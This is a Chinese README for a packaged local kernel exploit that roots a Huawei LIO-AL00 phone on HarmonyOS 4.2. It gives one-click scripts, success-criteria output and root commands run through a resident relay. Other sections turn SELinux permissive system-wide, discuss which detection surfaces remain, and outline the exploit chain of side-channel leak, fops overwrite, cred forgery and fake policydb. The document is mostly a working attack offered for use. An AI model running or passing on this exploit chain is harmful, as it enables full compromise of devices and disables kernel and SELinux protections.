# LIO-AL00 提权复现包（CVE-2026-43499 / IonStack-HW 移植）

> ⚠️ **2026-11-29 更新：已全部改为纯 BAT，PowerShell 版本移到 `legacy_ps1/`（仅备份）。**

## 0. 三个 BAT 就是全部（双击运行）

| BAT | 作用 | 什么时候用 |
|---|---|---|
| **`一键root.bat`** | **提权 + 装 Magisk**（合并，自动重试） | 每次设备开机后跑一次 |
| **`模块加载器.bat`** | 拖入模块 zip 安装 | Magisk 装好后装模块 |
| **`soft_reboot.bat`** | 软重启框架（Magisk 不丢） | 装完模块后跑 |

辅助：`00_check.bat` 看状态、`10_root.bat <命令>` 执行 root 命令。

### 典型流程

```
1) 一键root.bat                    → 拿到 root + Magisk（日志: logs\oneclick_*.log）
2) 模块加载器.bat                  → 拖入 zip 安装（输入 1 继续，0 退出并软重启）
3) soft_reboot.bat                 → 如果上一步没自动软重启，手动跑这个
```

### 关键实现要点（踩过的坑，已固化进脚本）

1. **装 Magisk 必须用 `hu`（relay 的 root 客户端），不能用 `su`** —— 提权刚成功时 Magisk 还没装，`su` 必然不存在。
2. **所有 adb 调用都加 `<nul`** —— 否则 `adb shell` 会抢 stdin，导致后面 `set /p` 读不到输入。
3. **root 检测用 `findstr` 读文件** —— `su -c id` 输出含 `gid=0(root)`，括号在 `if (...)` 块里会炸。
4. **成功判据 = `redirect live` + `root=1` + `exploit completed` 三者同时出现** —— 只看 `redirect live` 会把 CFI 失败误判成成功。
5. **exploit 输出必须先落到本地临时文件再 findstr** —— 否则读到上一次的残留，误判成功。
6. **exploit 可能让 adbd 断开** —— 脚本里会 `kill-server` + `start-server` 重连；设备本身不用重启。
7. **验证 adb 有输出时别用管道 `timeout`** —— 会报 `Input redirection is not supported`，改用 `ping -n N 127.0.0.1`。

---

# LIO-AL00 提权复现包（CVE-2026-43499 / IonStack-HW 移植）

> 目标设备：HUAWEI LIO-AL00（Mate30 Pro，麒麟 990 5G）
> 系统：HarmonyOS 4.2.0.136，内核 Linux 5.10.43
> 产出：uid=0 root shell（resident relay）+ SELinux permissive + KernelSU 模块可加载
> 源码工程：`../lion-port/`　　踩坑全记录：`../docs/lion-port踩坑总记录.md`

---

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 主机 | Windows（PowerShell 脚本）或 macOS/Linux/WSL/Git-Bash（sh 脚本） |
| adb | 能连上设备；默认找 `C:\Users\Administrator\adb\adb.exe`，否则用 PATH 里的 adb |
| 设备 | 已解锁、adb 调试已开、**非 HarmonyOS NEXT**（需 4.x，内核 5.10.43） |
| 设备状态 | **刚重启过的干净 boot 成功率最高**；连续失败时先冷却设备 10~15 分钟 |
| 无需 | 不需要 root、不需要解锁 bootloader |

## 2. 三分钟跑完（Windows）

```powershell
cd repro

# 可选：先做体检（adb / 设备 / 载荷是否齐）
powershell -ExecutionPolicy Bypass -File .\00_check.ps1

# 一键全流程：提权 -> 验证 -> 加载 KSU
powershell -ExecutionPolicy Bypass -File .\11_all_in_one.ps1
```

分步跑（推荐，方便看每步结果）：

```powershell
powershell -ExecutionPolicy Bypass -File .\01_exploit.ps1     # 提权（自动重启重试，默认 3 轮）
powershell -ExecutionPolicy Bypass -File .\02_verify.ps1      # 验证 root + permissive
powershell -ExecutionPolicy Bypass -File .\03_load_ksu.ps1    # 加载 kernelsu_lio.ko
```

macOS / Linux / WSL / Git-Bash：

```bash
cd repro
bash 01_exploit.sh
bash 03_load_ksu.sh
```

## 3. 成功判据（务必逐条确认）

**① 提权成功** —— `01_exploit` 输出里同时出现：

```
[+] hvc3: redirect live (nprim=3816 nodes=10 ALL permissive)
[+] pipe physrw pid=... done=1 root=1 kaslr=1
[+] exploit completed attempt=1/8 elapsed_ms=...
```

**② root shell 可用**：

```bash
adb shell '/data/local/tmp/hu -c id'
# uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell) context=u:object_r:init_tmpfs:s0
```

**③ permissive 生效**（能 mount，说明 SELinux 权限真的放开了）：

```bash
adb shell '/data/local/tmp/hu mkdir -p /data/local/tmp/m'
adb shell '/data/local/tmp/hu mount -t tmpfs tmpfs /data/local/tmp/m'   # 成功即生效
```

**④ KSU 加载成功**：

```bash
adb shell 'cat /proc/modules | grep kernelsu'
# kernelsu 196608 0 - Live ... (OE)
adb shell 'cat /sys/module/kernelsu/initstate'
# live
```

## 4. 脚本清单

| 文件 | 作用 |
|---|---|
| `_lib.ps1` | 公共函数（adb 封装 / 等 boot / 取 boot_id / 存 slide），被其它 ps1 dot-source |
| `00_check.ps1` | 体检：adb、设备在线、载荷齐全、当前 root/KSU 状态 |
| `01_exploit.ps1` | **提权主脚本**：重启重试循环，成功后把 slide 存进 `logs\last_slide.txt` |
| `02_verify.ps1` | 验证 uid=0 / 全 caps / mount 可用 / relay 存活 |
| `03_load_ksu.ps1` | 自动读 slide 并加载 `kernelsu_lio.ko`，校验 `/proc/modules` + `initstate` |
| `10_root.ps1` | 日常用：一条命令以 root 执行（自动区分简单命令 / 含元字符命令） |
| `11_all_in_one.ps1` | 00 -> 01 -> 02 -> 03 串起来 |
| `04_se_off.ps1` / `04_se_off.sh` | **关闭 SELinux**（显示层 bind mount + 行为层校验），可 `REPRO_SE_RESTORE=1` 恢复 |
| `12_exploit_seoff.ps1` | **一键：提权 + 关 SE**（01 + 04） |
| `14_magisk.ps1` | **一键：提权 + Magisk live 安装 + 管理器授权 + 验证 su**（推荐的管理器方案） |
| `13_ksu_late_load.ps1` | （备用）尝试 KernelSU late-load；**在 LIO 上不可用**，见 §5D |
| `soft_reboot.ps1` | **软重启框架**（装完模块后跑；内核不动，Magisk 不丢） |
| `bin/soft-reboot.sh` | 设备端软重启脚本（由上面那个 push 过去执行） |
| `01_exploit.sh` / `03_load_ksu.sh` / `10_root.sh` | bash 等价实现 |
| `bin/` | 载荷：cve-2026-43499（提权本体）、hu（root 客户端）、load_ko_lio（模块加载器）、kernelsu_lio.ko |
| `r00t.sh` | 设备端薄封装（可选，push 后用 `adb shell /data/local/tmp/r00t cmd ...`） |
| `ENV.md` | 环境变量总表（调参 / 诊断用） |
| `HU_PROTOCOL.md` | hu 协议说明（想自己写客户端时看） |
| `src/` | 可复用源码：`hu.c`（root 客户端，595 行）、`load_ko_lio.c`（KSU 加载器，246 行）、`build_all.bat` |
| `VERIFIED.md` | **验证记录**：哪些真机实测通过、哪些仅静态校验 |

## 5. 日常使用（拿到 root 之后）

```powershell
# 单条命令
.\10_root.ps1 id
.\10_root.ps1 ls -la /data/adb
.\10_root.ps1 cat /proc/modules

# 含 ; | > $ 等多条 / 复杂命令（自动走脚本文件方式）
.\10_root.ps1 "id; getenforce; ls /data/adb"

# 交互式 root shell（Ctrl-D 退出）
.\10_root.ps1 -i
```

bash：

```bash
bash 10_root.sh id
bash 10_root.sh "id; getenforce"
bash 10_root.sh -i
```

也可以直接用设备上的 hu：

```bash
adb shell '/data/local/tmp/hu -c id'                       # 单条
adb shell '/data/local/tmp/hu grep Cap /proc/self/status'  # hu 会把多个参数拼成一条命令
adb push my_script.sh /data/local/tmp/s.sh
adb shell '/data/local/tmp/hu -f /data/local/tmp/s.sh'     # 执行整段脚本（零引号依赖）
echo 'id' | adb shell '/data/local/tmp/hu'                 # 从 stdin 逐行执行
```

## 5B. 关闭 SELinux（getenforce -> Permissive）

### 为什么分两层做

| 层 | 含义 | 本方案 |
|---|---|---|
| **行为层** | 内核到底拦不拦操作 | 提权时 `SVC_PERM=1`（hvc3 伪造 policydb，permissive_map 全 1）→ `security_compute_av` 对**所有域/所有类别**返回 `allowed=0xffffffff`，且**不产生 audit 日志** |
| **显示层** | `getenforce` / `/sys/fs/selinux/enforce` 报什么 | 华为把这个值**编译期写死**（`get_selinux_enforcing: mov w0,#1; ret`，全 .text 无调用者），任何变量都改不了 → 改用 **bind mount 覆盖那个 sysfs 文件** |

### 一键（推荐）

```powershell
powershell -ExecutionPolicy Bypass -File .\12_exploit_seoff.ps1
```

### 分步 / 单独关（已有 root 时）

```powershell
.\04_se_off.ps1                          # 关闭（幂等，可重复跑）
$env:REPRO_SE_RESTORE=1; .\04_se_off.ps1  # 恢复 Enforcing
```

```bash
bash 04_se_off.sh
REPRO_SE_RESTORE=1 bash 04_se_off.sh
```

### 验证结果（实测）

```bash
adb shell getenforce                    # Permissive
adb shell cat /sys/fs/selinux/enforce   # 0
adb shell "/data/local/tmp/hu mount -t tmpfs tmpfs /data/local/tmp/m"   # 成功
```

### 作用范围与寿命

| 项 | 实测结论 |
|---|---|
| 全局还是仅 shell | **全局**：`/proc/1/ns/mnt` 与 relay 的 mnt ns inode 相同（`mnt:[4026533429]`），app 进程读到的也是 Permissive |
| 寿命 | **到重启为止**（bind mount 与伪造 policy 都是 RAM 状态，每次 boot 需重跑） |
| 可逆 | 是，`umount /sys/fs/selinux/enforce` 立即回 Enforcing |
| 副作用 | `/proc/self/mountinfo` 会多一条 bind 记录（极少数深度检测面） |
| mmap status 页 | `libselinux` 的 `selinux_status_open` 走 `/sys/fs/selinux/status` 的 mmap，**骗不过**；但该字段在 relax 前后都是恒定值，不算暴露面 |

### 更彻底但没必要的内核级做法（记录备查）

- 改 `sel_read_enforce` 里的指令字 `0x52800023 -> 0x52800000`（`mov w3,#1` -> `#0`）= 内核级真 Permissive；
  但 `.text` 是只读，本地写原语写不了（值必须是 `0xffffffc0` 形态指针），且需要 EL2 代写通道，风险高。详见 `../15_se_off/README.md`。
- 摘除 LSM 钩子链（`security_hook_heads`，.data 可写）：可行但写坏即内核异常，行为上不比现在更放开。**不推荐**。

---

## 5C. Magisk live 安装（推荐的管理器，实测可用）

### 一键

```powershell
powershell -ExecutionPolicy Bypass -File .\14_magisk.ps1
```

它会自动完成：提权（拿到 root + permissive）→ 部署 Magisk 31.1 payload → 跑 live 安装（`magiskd` 起来）→ 装管理器 APK → 授权 shell/管理器 → 验证 `su`。

### 手动分步（等价）

```powershell
# 前提：01_exploit 已成功（root + permissive，mount 可用）
# payload 已在 bin/magisk-payload/，脚本在 bin/magisk-43499-device.sh

adb shell "/data/local/tmp/hu mkdir -p /data/local/tmp/magisk-adb/assets"
# ... 推送 payload ...
adb shell "/data/local/tmp/hu sh /data/local/tmp/magisk-adb/setup.sh up"

# 授权（否则 su 报 Permission denied）
adb shell "/data/local/tmp/hu /debug_ramdisk/magisk --sqlite \
  \"INSERT OR REPLACE INTO policies (uid,policy,until,logging,notification) VALUES(2000,2,0,1,1)\""

# 验证
adb shell su -c id          # uid=0(root)
adb shell /debug_ramdisk/magisk -v   # 31.1:MAGISK:R
```

### 实测结果（本机）

```
Magisk    : 31.1:MAGISK:R (31100)     ← 管理器 UI 正常显示版本
magiskd   : 运行中
MAGISKTMP : /debug_ramdisk
su -c id  : uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell)
管理器 UI : 主页 | 模块 | 超级用户 | 日志 | 设置   (全部可用)
```

### 原理

用的是 **Magisk 官方 v31.1 `scripts/avd_setup.sh`** 的移植版（`bin/magisk-43499-device.sh`）：
给「已经有 root 的调试机」做 **live（临时）安装**——把 Magisk 装进 RAM（`/debug_ramdisk` 的 tmpfs），
不改 boot 镜像、不写系统分区。

关键步骤：

| 步 | 做什么 | 为什么需要 permissive |
|---|---|---|
| 1 | 停 magiskd / zygote | — |
| 2 | 在 `/debug_ramdisk` 挂 tmpfs 作为 MAGISKTMP | **mount 需要放行** |
| 3 | 部署 magisk/magiskpolicy/busybox 到 MAGISKTMP + `/data/adb/magisk` | 写 /data 需要放行 |
| 4 | `magiskpolicy --live` 加载 SELinux 规则 | ⚠️ 见下方已知问题 |
| 5-6 | 模拟开机（post-fs-data → zygote → service） | `stop`/`start` 需要 root |
| 7 | 启动 magiskd | — |

### 已知问题 / 限制

| 项 | 现象 | 影响 |
|---|---|---|
| `magiskpolicy --live` 段错误 | 报 `class memfd_file does not exist` 后 `Segmentation fault` | 已默认跳过；**不影响 magiskd/su/管理器/Zygisk/LSPosed**（实测全部可用） |
| 重启失效 | live 安装是 RAM-only | 每次开机重跑 `14_magisk.ps1` 即可（payload 在 /data 上不用重推） |
| 首次 `su` 需授权 | 未授权时返回 `Permission denied`（这是 Magisk 正常行为） | 脚本已自动写 policies 表授权；手动用 GUI 点「允许」也行 |
| Zygisk | **可启用**（见 §5C-3）；关键是 zygisk 配置必须在 magiskd 首次启动前写好 | — |

---

## 5C-2. 软重启（装完模块后用这个，别用 adb reboot）

### 为什么要软重启

Magisk 是 **live 安装**：全靠 `/debug_ramdisk` 上的 tmpfs + `magiskd` 进程。

| 操作 | 内核 | tmpfs + magiskd | 模块 | 结果 |
|---|---|---|---|---|
| `adb reboot`（硬重启） | 重启 | **全丢** | 丢 | ❌ 得重跑 `14_magisk.ps1` 再装一遍 |
| **软重启**（本命令） | **不动** | **保留** | 通过 `magisk --post-fs-data` **重新挂载生效** | ✅ 模块生效，不用重装 |

### 一条命令

```powershell
cd repro
powershell -ExecutionPolicy Bypass -File .\soft_reboot.ps1
```

它会做（全部以 root 身份，经 relay）：

```bash
setprop sys.boot_completed 0        # 标记"正在启动"
stop                                # 停 zygote + system_server（框架全停）
/debug_ramdisk/magisk --post-fs-data  # ← 关键：重新挂载所有已装模块
start                               # 起框架
# 等 sys.boot_completed=1，然后自检 magiskd / system_server / su
```

### 判据（脚本会自动核对）

```
kernel uptime before : 1210s
kernel uptime after  : 1229s   ← 增量 19s，不归零 = 确认没硬重启
magiskd: running (pid 16663)   ← 同一个 pid，进程没死
magisk: 31.1:MAGISK:R
su -c id: uid=0(root)
```

**如果 uptime 归零** 说明设备真的重启了（那不是软重启）。

### 完整模块工作流

```
1) 14_magisk.ps1              # 提权 + Magisk live 安装（只需一次/每次开机）
2) 管理器里安装模块 zip       # 或 magisk --install-module xxx.zip
3) soft_reboot.ps1           # 软重启 -> 模块生效（不要 adb reboot！）
```

> Magisk 内部**不含**任何自动重启（`magisk-43499-device.sh` 的 `[5/7] 安装模块` 只装不重启），
> 重启时机完全由你手动决定。

---

## 5C-3. Zygisk + LSPosed（已实测打通）

### 一键流程（两条命令）

```powershell
cd repro

# 1) 提权 + Magisk live 安装 + 装 LSPosed 模块（zygisk 自动预置）
$env:REPRO_MODULE = "E:\LSPosed-v2.2.1-7912-release.zip"
powershell -ExecutionPolicy Bypass -File .\14_magisk.ps1

# 2) 软重启，让 Zygisk 注入 zygote、LSPosed 激活
powershell -ExecutionPolicy Bypass -File .\soft_reboot.ps1

# 3)（只需一次）装 LSPosed 管理器
adb shell su -c "pm install -r /data/adb/modules/zygisk_lsposed/manager.apk"
```

### 关键：zygisk 必须在 magiskd 首次启动前写好

`magiskd` **只在第一次启动时读一次** `settings` 表里的 `zygisk` 开关。

| 做法 | 结果 |
|---|---|
| ❌ magiskd 已经在跑，之后再写 `zygisk=1`，然后软重启 | 引擎永不重建：`/debug_ramdisk/.magisk/zygisk/` 不存在、管理器显示「禁用」、模块 `post-fs-data` 被 `ignore` |
| ✅ **在 `magisk-43499-device.sh` 的 `[4/7]` 之前**（magiskd 首次启动前）写 `zygisk=1` | magiskd 启动即启用；管理器显示「重启后生效」；软重启后 Zygisk 注入成功 |

设备脚本里已经自动做了这件事（`[4/7]` 步骤开头那几行 SQL），不需要手动干预。

### 实测结果

```
magisk.log   : zygisk_lsposed: exec [service.sh]      (此前是 ignore)
lspd         : root 11253  S lspd                     (运行中)
/data/adb/lspd: config/ log/ log.old/ lock monitor     (结构完整)
管理器        : org.lsposed.manager 2.2.1 (7912)
管理器 UI     : 概览 | 模块 | 仓库 | 设置   (无「未激活」警告)
界面风格      : **Miuix**（LSPosed 2.x 内置，已选中）
```

### 另外两个坑

1. **`magisk --stop` 会卸载 `/debug_ramdisk` 的 tmpfs**，直接把 live 安装毁掉（不是只停 daemon）。想重启 magiskd 只能重新安装，别事后 `--stop`。
2. **模块要在「系统已经起来」之后再装**（社区作者的经验：「装上给 init 杀了 / 等进系统」）。我们的一键脚本是在 Magisk live 安装 + zygote 启动之后才装模块，已满足这一点。

> LSPosed 自带 **Miuix** 界面风格（设置 → 主题 → 界面风格 → Miuix），不用自己写 Miuix UI。

---

## 5D. 为什么不走 KernelSU（结论）

已完整验证过，结论：**这台设备上 KernelSU 无法直接用**，需要从源码自己适配。

| 尝试 | 结果 | 原因（已验证） |
|---|---|---|
| 我们手上的 `kernelsu_lio.ko`（LSM 版，`ksu_scmr` 编译） | 模块能 insmod，`initstate=live`，但 **KernelSU 管理器显示「未安装」** | 它属于 KSUN/SukiSU 的 supercall 分支，**uapi 协议与任何我们拿到的 ksud 都不匹配**：ksud 查询内核版本得到 `KernelSU version: 0`，所有 feature 都是 `NOT_SUPPORTED` |
| SukiSU-Ultra 官方 LKM（`lkm-aarch64-android12-5.10_kernelsu.ko`，ksud 3.2.5 配套） | 加载失败 | LIO 内核 **没有 `CONFIG_KPROBES`**（`register_kprobe` 等 10 个符号完全不存在），而该 LKM 依赖 kprobe hook；`ksuinit` 通过 `/proc/kallsyms` 解析符号也受阻（华为 `kptr_restrict=2`） |
| ksud 3.2.5 `late-load` | 卡在不同阶段 | ① 无 KMI 信息（`/vendor/lib/modules` 非标准）→ 需 `--kmi android12-5.10` 绕过；② 内嵌 ko 需要 kprobe → 加载失败；③ `kptr_restrict=2` 导致符号地址全 0 |

**要走 KSU 只能**：拿 SukiSU/KernelSU-Next 源码，改成 **LSM hook 模式**（不用 kprobe）为 5.10.43/LIO 编译，并配套同版本 userspace。这是独立的大工程，且本机 LSM hook 完整（`security_hook_heads`/`selinux_hooks` 都在），技术上是可行的。

**所以现在选 Magisk**：它能用，管理器完整，`su` 正常，模块系统可用。

---

## 6. 故障排查

`01_exploit` 每轮都会打印失败分类，对照下表：

| 输出 | 含义 | 处理 |
|---|---|---|
| `CFI ENOTTY` | exp64 写落地了，但 fake_fops 页内容坏了 | **必须重启**（脚本下轮自动重启）；同 boot 不能重试 |
| `leak failed` / `died before CFI` | KernelSnitch 泄漏失败（概率性侧信道） | 正常现象，重试即可；设备疲劳时冷却 10~15 分钟 |
| `hvc3 redirect never reached` | CFI 过了但 hvc3 前崩 | 看 `logs\exploit_*.log` 里最后一行 |
| `device offline` / 重启后连不上 | panic 重启中 | 等 boot（脚本内置 240s 等待） |
| `no relay answering` | 提权没成功（或设备已重启） | 重跑 01 |
| `kernelsu not in /proc/modules` | slide 与当前 boot 不匹配 | 设备重启过就重跑 01，slide 每次 boot 都会变 |
| `mount failed` | permissive 没生效 | 确认 01 输出里有 `redirect live` |

**成功率现实预期**：单轮成功约 30~50%（瓶颈是 KernelSnitch 侧信道 + exp64 写原语的页保持），
3 轮重启重试整体约 70~85%。设备刚冷却、刚重启时最高。

## 7. 想重新编译

源码在 `../lion-port/`：

```bat
cd ..\lion-port
build_all.bat
```

产物：`build\LIO-AL00\bin\` 下的 cve-2026-43499 / cve-exp64 / hu（cve-exp64 已内嵌进主程序，无需单独 push）。
拷回 `repro\bin\` 即可。

KSU 载荷来源：
- `kernelsu_lio.ko` <- `../14_ksu_load/kernelsu_lio.ko`
- `load_ko_lio` <- `../10_ksu_lio/load_ko_lio_new`（**必须是 new 版**：205 个符号的那份）

## 8. 已知限制

1. **每次 boot 都要重跑**（slide / sid / boot_id 全变；内核里没有持久化）。
2. **不要中途杀进程**：relay 依赖 exp64 子进程保持 payload 页；进程没了 root 通道即失效。
3. **`getenforce` 仍显示 Enforcing** —— 这是设计如此（fake policydb 的 permissive_map），不是失败。
4. `cgroup_escape` 已跳过（SKIP_CGROUP=1），relay 可能被 adbd 的 cgroup 清理波及；
   长时间使用后 hu 无响应就重跑 01。
5. KSU 模块加载**依赖 permissive**：enforcing 下 `init_module` 恒返回 EPERM。

## 9. 原理一页版

```
1) KernelSnitch 泄漏一个 order-3 mm_struct 页 -> exp64 用它做 payload
2) exp64 stamp + trigger：rb_erase 把 ashmem_misc.fops 改写成 fake_fops（payload 页里的表）
3) 打开 ashmem 得到 configfs 任意读写通道（伪造 configfs_buffer：16MB 块寻址）
4) fk3：fork + unshare(CLONE_NEWUSER) 拿到一个 cred 对象（fobj），
   parent 用 configfs 把 fobj 改写成 uid=0 / 全 caps / user_ns=init
5) HKIP：fork 前先 setresuid(0) 让自己位合法置位（否则 uid=0 进程 fork 必 BUG）
6) worker 走 gid0 两阶段 setresuid（enroll -> r1 -> r2），把 cred 换成真 slab 对象
7) hvc3：伪造 selinux_policy（sidtab 用真的 + policydb 头部副本 + permissive_map 全 1），
   先 flush AVC/audit，再把 state.policy 指向它 -> 全系统 permissive
8) relay（worker 自己，不 fork）部署 hu 客户端并常驻，服务 abstract socket wlz_hu_v3
9) 之后任意进程执行 hu -c / hu -f 即等于 root 执行
```

关键坑（详细见 `../docs/lion-port踩坑总记录.md`）：
- redirect 必须写 `fake`（写 `fake+8` 会让内核把 policydb 首字段当 sidtab 指针 -> 随机崩）
- fake 结构必须放在被 payload socketpair 钉住的页内（+0x2500）
- 不能碰 `.bss`（LIO 的 .bss 边界与 WLZ 不同，且含未初始化活对象）
